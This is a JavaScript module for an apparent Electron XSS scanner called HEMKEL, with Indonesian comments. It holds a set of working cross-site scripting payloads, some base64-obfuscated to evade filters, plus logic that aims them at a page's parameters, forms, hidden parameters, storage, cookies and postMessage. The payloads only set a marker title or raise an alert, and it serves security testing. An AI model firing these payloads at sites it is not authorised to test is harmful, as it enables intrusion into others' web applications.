// Util murni GUI Electron HEMKEL — dipakai renderer + dites via node.
(function (root, factory) {
  const api = factory();
  if (typeof module === "object" && module.exports) module.exports = api;
  root.HemkelUtils = api;
})(typeof self !== "undefined" ? self : this, function () {
  "use strict";

  const SEARCH_ENGINES = {
    duckduckgo: "https://duckduckgo.com/?q=",
    google: "https://www.google.com/search?q=",
    bing: "https://www.bing.com/search?q=",
  };

  function isLocalHost(host) {
    return ["localhost", "127.0.0.1", "[::1]", "::1"].includes(
      String(host || "").toLowerCase());
  }

  // Input omnibox -> URL. "example.com/x" -> https, "localhost:8765" -> http,
  // teks bebas -> pencarian. Skema berbahaya (javascript:, data:, file:)
  // tidak pernah diteruskan sebagai navigasi dari omnibox.
  function normalizeOmnibox(input, engine) {
    const s = String(input || "").trim();
    if (!s) return "";
    if (/^(javascript|data|vbscript|file|about|chrome|devtools):/i.test(s)) {
      return "";
    }
    if (/^https?:\/\//i.test(s)) return s;
    const looksLikeHost =
      /^[^\s]+\.[a-z]{2,}(:\d+)?([/?#].*)?$/i.test(s) ||
      /^(localhost|127\.0\.0\.1|\[::1\])(:\d+)?([/?#].*)?$/i.test(s) ||
      /^\d{1,3}(\.\d{1,3}){3}(:\d+)?([/?#].*)?$/.test(s);
    if (looksLikeHost && !s.includes(" ")) {
      const host = s.split("/")[0].split(":")[0];
      return (isLocalHost(host) ? "http://" : "https://") + s;
    }
    const base = SEARCH_ENGINES[engine] || SEARCH_ENGINES.duckduckgo;
    return base + encodeURIComponent(s);
  }

  function isScannableUrl(url) {
    try {
      const u = new URL(url);
      return u.protocol === "http:" || u.protocol === "https:";
    } catch (e) {
      return false;
    }
  }

  // Body POST urlencoded hasil tangkapan browser: kembalikan string aman
  // untuk di-scan ulang, atau null bila mengandung field sensitif.
  const SENSITIVE_FIELD =
    /(password|passwd|pwd|otp|mfa|2fa|csrf|xsrf|authenticity|api[_-]?key|secret|(^|[_-])token([_-]|$)|(^|[_-])pass([_-]|$))/i;
  function sanitizePostBody(body) {
    if (!body || typeof body !== "string" || body.length > 8192) return null;
    if (/[\r\n]/.test(body)) return null;
    let params;
    try {
      params = new URLSearchParams(body);
    } catch (e) {
      return null;
    }
    const kept = [];
    for (const [name, value] of params.entries()) {
      if (SENSITIVE_FIELD.test(name)) return null; // ada password/token: skip total
      kept.push([name, value]);
    }
    if (!kept.length) return null;
    return new URLSearchParams(kept).toString();
  }

  function hostOf(url) {
    try {
      return new URL(url).host;
    } catch (e) {
      return "";
    }
  }

  // Payload auto-inject: bukan alert (memblokir), tapi set document.title
  // ke token unik — title berubah = JS benar-benar eksekusi di Chromium.
  function markerPayloads(token) {
    // Token dibangun via String.fromCharCode: payload hanya berisi
    // angka kode karakter, TIDAK mengandung token maupun potongannya.
    // Aplikasi yang memantulkan input ke <title>/search history sebagai
    // teks — termasuk yang menormalisasi query dengan membuang quote/
    // plus sehingga potongan token tersambung lagi (kasus Kagi Maps) —
    // tidak akan pernah menghasilkan token utuh. Title hanya menjadi
    // token bila JS benar-benar menjalankan fromCharCode-nya.
    const codes = [...token].map((c) => c.charCodeAt(0)).join(",");
    const set = "document.title=String.fromCharCode(" + codes + ")";
    return [
      { name: "html", payload: "<img src=x onerror=\"" + set + "\">",
        alertPayload: "<img src=x onerror=alert('HEMKEL-XSS')>" },
      { name: "attr-breakout",
        payload: "\"><img src=x onerror=\"" + set + "\">",
        alertPayload: "\"><img src=x onerror=alert('HEMKEL-XSS')>" },
      { name: "attr-single",
        payload: "'><img src=x onerror=\"" + set + "\">",
        alertPayload: "'><img src=x onerror=alert('HEMKEL-XSS')>" },
      { name: "js-string", payload: "';" + set + ";//",
        alertPayload: "';alert('HEMKEL-XSS');//" },
      { name: "js-template", payload: "${" + set + "}",
        alertPayload: "${alert('HEMKEL-XSS')}" },
      { name: "svg-onload", payload: "<svg onload=\"" + set + "\">",
        alertPayload: "<svg onload=alert('HEMKEL-XSS')>" },
      // --- agresif: base64 + vektor unik (WAF/filter keyword lolos,
      // sink DOM yang menolak <img>/<svg> standar tetap kena) ---
      { name: "base64-eval",
        payload: "<svg onload=\"eval(atob('" + btoa(set) + "'))\">",
        alertPayload: "<svg onload=\"eval(atob('" +
          btoa("alert('HEMKEL-XSS')") + "'))\">" },
      { name: "base64-img",
        payload: "<img src=x onerror=\"eval(atob('" + btoa(set) + "'))\">",
        alertPayload: "<img src=x onerror=\"eval(atob('" +
          btoa("alert('HEMKEL-XSS')") + "'))\">" },
      { name: "details-ontoggle",
        payload: "<details open ontoggle=\"" + set + "\">",
        alertPayload: "<details open ontoggle=\"alert('HEMKEL-XSS')\">" },
      { name: "autofocus-input",
        payload: "<input autofocus onfocus=\"" + set + "\">",
        alertPayload: "<input autofocus onfocus=\"alert('HEMKEL-XSS')\">" },
      { name: "svg-animate",
        payload: "<svg><animate onbegin=\"" + set +
          "\" attributeName=x dur=1s>",
        alertPayload: "<svg><animate onbegin=\"alert('HEMKEL-XSS')\" " +
          "attributeName=x dur=1s>" },
      { name: "video-onerror",
        payload: "<video><source onerror=\"" + set + "\">",
        alertPayload: "<video><source onerror=\"alert('HEMKEL-XSS')\">" },
      { name: "math-mxss",
        payload: "<math><mtext><mglyph><style><!--</style>" +
          "<img title=\"--><img src=1 onerror=" + set + ">\">",
        alertPayload: "<math><mtext><mglyph><style><!--</style>" +
          "<img title=\"--><img src=1 onerror=alert('HEMKEL-XSS')>\">" },
      { name: "iframe-srcdoc",
        payload: "<iframe srcdoc=\"&lt;svg onload=&quot;" + set +
          "&quot;&gt;\">",
        alertPayload: "<iframe srcdoc=\"&lt;svg onload=&quot;" +
          "alert('HEMKEL-XSS')&quot;&gt;\">" },
      { name: "data-uri-object",
        payload: "<object data=\"data:text/html;base64," +
          btoa("<svg onload=" + set + ">") + "\">",
        alertPayload: "<object data=\"data:text/html;base64," +
          btoa("<svg onload=alert('HEMKEL-XSS')>") + "\">" },
    ];
  }

  // URL injeksi untuk sumber hash / parameter query.
  function buildInjectUrl(url, source, payload) {
    const u = new URL(url);
    if (source.kind === "hash") {
      u.hash = payload;
    } else if (source.kind === "query") {
      u.searchParams.set(source.param, payload);
    } else if (source.kind === "path") {
      // retokenize: segmen payload lama diganti, bukan ditumpuk
      const base = u.pathname.replace(/\/+$/, "")
        .replace(/\/[^/]*HEMKELXSS[^/]*$/i, "");
      u.pathname = base + "/" + encodeURIComponent(payload);
      u.search = ""; u.hash = "";
    } else {
      return "";
    }
    return u.toString();
  }

  const DANGEROUS_ACTION =
    /\/(logout|signout|delete|remove|destroy|drop|unsubscribe)(\/|$|\?)/i;
  // hidden TIDAK di-skip: field hidden (redirect/ref/lang/id) permukaan
  // injeksi nyata; yang sensitif tetap dibuang via SENSITIVE_NAME.
  const SKIP_INPUT_TYPES = new Set(["password", "file", "submit", "button",
    "checkbox", "radio", "image", "reset"]);
  // Kandidat hidden parameter: parameter yang tidak muncul di URL/form
  // tapi sering dibaca server/JS (reflected tanpa pernah ditautkan).
  const COMMON_HIDDEN_PARAMS = ["q", "query", "search", "keyword", "term",
    "input", "name", "title", "message", "comment", "redirect", "url",
    "next", "return", "callback", "lang", "theme", "debug", "test", "ref",
    "source", "file", "path", "template", "view", "sort", "filter",
    "category", "tag", "page", "id", "type", "mode", "action", "format",
    "data", "value", "author", "email", "username", "content"];
  const SENSITIVE_NAME =
    /(password|passwd|pwd|otp|mfa|2fa|csrf|xsrf|authenticity|api[_-]?key|secret|(^|[_-])token([_-]|$))/i;

  // Dari inventory DOM halaman -> daftar job auto-inject yang aman diuji:
  // hash, parameter query, field form (tanpa password), input yatim.
  // Maksimal dibatasi agar satu halaman tidak membanjiri target.
  function planInjectJobs(inventory, token) {
    const jobs = [];
    const url = inventory.url;
    if (!isScannableUrl(url)) return jobs;
    const payloads = markerPayloads(token);
    const pick = (...names) =>
      payloads.filter((p) => names.includes(p.name));

    for (const p of pick("html", "attr-breakout", "js-string", "js-template",
        "base64-eval", "details-ontoggle", "math-mxss")) {
      jobs.push({ kind: "hash", type: "dom", method: "GET", param: "#hash",
        label: "DOM location.hash", payloadName: p.name,
        payload: p.payload, alertPayload: p.alertPayload,
        url: buildInjectUrl(url, { kind: "hash" }, p.payload),
        pocUrl: buildInjectUrl(url, { kind: "hash" }, p.alertPayload) });
    }
    for (const param of (inventory.queryParams || []).slice(0, 5)) {
      for (const p of pick("html", "attr-breakout", "attr-single", "js-string",
          "js-template", "base64-eval", "svg-animate")) {
        jobs.push({ kind: "query", type: "reflected", method: "GET",
          param, label: "parameter query ?" + param,
          payloadName: p.name, payload: p.payload,
          alertPayload: p.alertPayload,
          url: buildInjectUrl(url, { kind: "query", param }, p.payload),
          pocUrl: buildInjectUrl(url, { kind: "query", param },
            p.alertPayload) });
      }
    }
    let fieldJobs = 0;
    for (const form of inventory.forms || []) {
      if (form.hasPassword) continue;
      if (DANGEROUS_ACTION.test(form.action || "")) continue;
      for (const field of form.fields || []) {
        if (fieldJobs >= 8) break;
        if (!field.name || SKIP_INPUT_TYPES.has(field.type) ||
            SENSITIVE_NAME.test(field.name)) continue;
        fieldJobs++;
        for (const p of pick("html", "attr-breakout", "attr-single",
            "base64-eval", "details-ontoggle")) {
          jobs.push({ kind: "form", type: "reflected",
            method: (form.method || "GET").toUpperCase(),
            param: field.name,
            label: "input form " + form.method + " " +
              (form.action || url) + " field=" + field.name,
            payloadName: p.name, payload: p.payload,
            alertPayload: p.alertPayload, url, pocUrl: "",
            formIndex: form.index, fieldName: field.name });
        }
      }
    }
    let orphanJobs = 0;
    for (const input of inventory.orphanInputs || []) {
      if (orphanJobs >= 5) break;
      const name = input.name || input.id;
      if (!name || SKIP_INPUT_TYPES.has(input.type) ||
          SENSITIVE_NAME.test(name)) continue;
      orphanJobs++;
      for (const p of pick("html", "base64-eval", "svg-onload")) {
        jobs.push({ kind: "orphan", type: "dom", method: "DOM",
          param: name, label: "input tanpa form #" + name +
            " (event input/change/Enter)",
          payloadName: p.name, payload: p.payload,
          alertPayload: p.alertPayload, url, pocUrl: "",
          inputId: input.id || "", inputName: input.name || "" });
      }
    }
    // link berparameter + URL dalam dari atribut/script/iframe/data-*:
    // permukaan yang sering luput (kasus XSS game: target di iframe
    // /level1/frame?query=1, bukan di halaman utama)
    let linkJobs = 0;
    const seenLink = new Set();
    const addUrlParamJobs = (href, params, kind, labelPrefix, payloadNames, cap) => {
      if (!isScannableUrl(href)) return;
      for (const param of params || []) {
        if (linkJobs >= cap) return;
        const key = href.split(/[?#]/)[0] + "?" + param;
        if (seenLink.has(key)) continue;
        seenLink.add(key);
        linkJobs++;
        for (const p of pick(...payloadNames)) {
          jobs.push({ kind, type: "reflected", method: "GET",
            param, label: labelPrefix + " ?" + param + " " + href,
            payloadName: p.name, payload: p.payload,
            alertPayload: p.alertPayload,
            url: buildInjectUrl(href, { kind: "query", param }, p.payload),
            pocUrl: buildInjectUrl(href, { kind: "query", param },
              p.alertPayload) });
        }
      }
    };
    for (const link of inventory.linksWithParams || []) {
      addUrlParamJobs(link.href, link.params, "link", "parameter link",
        ["html", "base64-eval"], 10);
    }
    for (const frame of inventory.frames || []) {
      addUrlParamJobs(frame.src, frame.queryParams, "frame",
        "parameter iframe", ["html", "attr-breakout", "base64-eval"], 24);
      // form/input di dalam iframe same-origin: navigasi langsung ke URL
      // frame di webview tes, formIndex berlaku di dokumen frame itu
      let frameFields = 0;
      for (const form of frame.forms || []) {
        if (form.hasPassword || DANGEROUS_ACTION.test(form.action || "")) continue;
        for (const field of form.fields || []) {
          if (frameFields >= 4) break;
          if (!field.name || SKIP_INPUT_TYPES.has(field.type) ||
              SENSITIVE_NAME.test(field.name)) continue;
          frameFields++;
          const p = payloads[0];
          jobs.push({ kind: "form", type: "reflected",
            method: (form.method || "GET").toUpperCase(), param: field.name,
            label: "input form iframe " + frame.src + " field=" + field.name,
            payloadName: p.name, payload: p.payload,
            alertPayload: p.alertPayload, url: frame.src, pocUrl: "",
            formIndex: form.index, fieldName: field.name });
        }
      }
      for (const input of frame.orphanInputs || []) {
        const name = input.name || input.id;
        if (!name || SKIP_INPUT_TYPES.has(input.type) ||
            SENSITIVE_NAME.test(name)) continue;
        const p = payloads[0];
        jobs.push({ kind: "orphan", type: "dom", method: "DOM", param: name,
          label: "input iframe tanpa form #" + name + " " + frame.src,
          payloadName: p.name, payload: p.payload,
          alertPayload: p.alertPayload, url: frame.src, pocUrl: "",
          inputId: input.id || "", inputName: input.name || "" });
        break;
      }
    }
    for (const deep of inventory.deepUrls || []) {
      addUrlParamJobs(deep.href, deep.params, "deepurl",
        "URL dalam (" + (deep.source || "atribut/script") + ")",
        ["html", "base64-eval", "iframe-srcdoc"], 40);
    }
    // hidden parameter hasil mining JS/JSON (searchParams.get('x') dsb.)
    // + wordlist parameter umum: ditambahkan sebagai parameter baru
    const existing = new Set(inventory.queryParams || []);
    const mined = (inventory.minedParams || [])
      .filter((n) => /^[A-Za-z0-9_.-]{1,40}$/.test(n) &&
        !existing.has(n) && !SENSITIVE_NAME.test(n));
    let hiddenJobs = 0;
    for (const param of [...new Set(mined)].slice(0, 10)) {
      existing.add(param); hiddenJobs++;
      for (const p of pick("html", "attr-breakout", "base64-eval")) {
        jobs.push({ kind: "hidden", type: "reflected", method: "GET",
          param, label: "hidden parameter hasil mining JS ?" + param,
          payloadName: p.name, payload: p.payload,
          alertPayload: p.alertPayload,
          url: buildInjectUrl(url, { kind: "query", param }, p.payload),
          pocUrl: buildInjectUrl(url, { kind: "query", param },
            p.alertPayload) });
      }
    }
    for (const param of COMMON_HIDDEN_PARAMS) {
      if (hiddenJobs >= 30) break;
      if (existing.has(param)) continue;
      existing.add(param); hiddenJobs++;
      const p = payloads[0];
      jobs.push({ kind: "hidden", type: "reflected", method: "GET",
        param, label: "hidden parameter umum ?" + param,
        payloadName: p.name, payload: p.payload,
        alertPayload: p.alertPayload,
        url: buildInjectUrl(url, { kind: "query", param }, p.payload),
        pocUrl: buildInjectUrl(url, { kind: "query", param },
          p.alertPayload) });
    }
    // segmen path: refleksi di error page / routing path
    {
      const p = payloads[0];
      jobs.push({ kind: "path", type: "reflected", method: "GET",
        param: "path", label: "segmen path URL",
        payloadName: p.name, payload: p.payload,
        alertPayload: p.alertPayload,
        url: buildInjectUrl(url, { kind: "path" }, p.payload),
        pocUrl: buildInjectUrl(url, { kind: "path" }, p.alertPayload) });
    }
    // postMessage: listener yang menulis data pesan ke DOM
    for (const p of pick("html", "base64-eval", "svg-onload",
        "details-ontoggle")) {
      jobs.push({ kind: "postmessage", type: "dom", method: "DOM",
        param: "postMessage", label: "window.postMessage ke halaman+iframe",
        payloadName: p.name, payload: p.payload,
        alertPayload: p.alertPayload, url, pocUrl: "" });
    }
    // storage keys yang sudah ada + kunci umum yang sering dirender
    const storageKeys = [...new Set([...(inventory.storageKeys || []),
      "name", "search", "query", "theme", "lang", "message"])]
      .filter((k) => /^[A-Za-z0-9_.-]{1,40}$/.test(k) &&
        !SENSITIVE_NAME.test(k)).slice(0, 6);
    for (const key of storageKeys) {
      for (const p of pick("html", "base64-eval")) {
      jobs.push({ kind: "storage", type: "dom", method: "DOM", param: key,
        label: "localStorage/sessionStorage[" + key + "] lalu reload",
        payloadName: p.name, payload: p.payload,
        alertPayload: p.alertPayload, url, pocUrl: "", storageKey: key });
      }
    }
    // cookie non-sensitif yang terbaca JS + nama umum yang sering dirender
    const cookieNames = [...new Set([...(inventory.cookieNames || []),
      "lang", "theme", "name", "search"])]
      .filter((k) => /^[A-Za-z0-9_.-]{1,40}$/.test(k) &&
        !SENSITIVE_NAME.test(k) &&
        !/(session|auth|jwt|sid)/i.test(k)).slice(0, 5);
    for (const name of cookieNames) {
      for (const p of pick("html", "base64-eval")) {
      jobs.push({ kind: "cookie", type: "reflected", method: "GET",
        param: name, label: "cookie " + name + " lalu reload",
        payloadName: p.name, payload: p.payload,
        alertPayload: p.alertPayload, url, pocUrl: "", cookieName: name });
      }
    }
    return jobs.slice(0, 160);
  }

  // Ganti token job dengan token unik per job. Payload harus dibangun
  // ulang dari markerPayloads (token di dalamnya terpecah, jadi replace
  // string token utuh tidak akan pernah kena), URL injeksi dibangun ulang
  // untuk kind hash/query/link; form/orphan URL-nya halaman itu sendiri.
  function retokenizeJob(job, newToken) {
    const fresh = markerPayloads(newToken)
      .find((p) => p.name === job.payloadName);
    if (!fresh) return { ...job };
    const out = { ...job, payload: fresh.payload };
    if (job.kind === "hash") {
      out.url = buildInjectUrl(job.url, { kind: "hash" }, fresh.payload);
    } else if (job.kind === "path") {
      out.url = buildInjectUrl(job.url, { kind: "path" }, fresh.payload);
    } else if (["query", "link", "frame", "deepurl", "hidden"]
        .includes(job.kind)) {
      out.url = buildInjectUrl(job.url,
        { kind: "query", param: job.param }, fresh.payload);
    }
    return out;
  }

  function verdictKind(verdict) {
    if (["EXECUTION-CONFIRMED", "BLIND-CONFIRMED"].includes(verdict)) return "exec";
    if (["DOM-INDICATION", "BLIND-SENT"].includes(verdict)) return "dom";
    return "refl";
  }

  return { normalizeOmnibox, isScannableUrl, sanitizePostBody, hostOf,
           verdictKind, markerPayloads, buildInjectUrl, planInjectJobs,
           retokenizeJob, COMMON_HIDDEN_PARAMS,
           SEARCH_ENGINES };
});
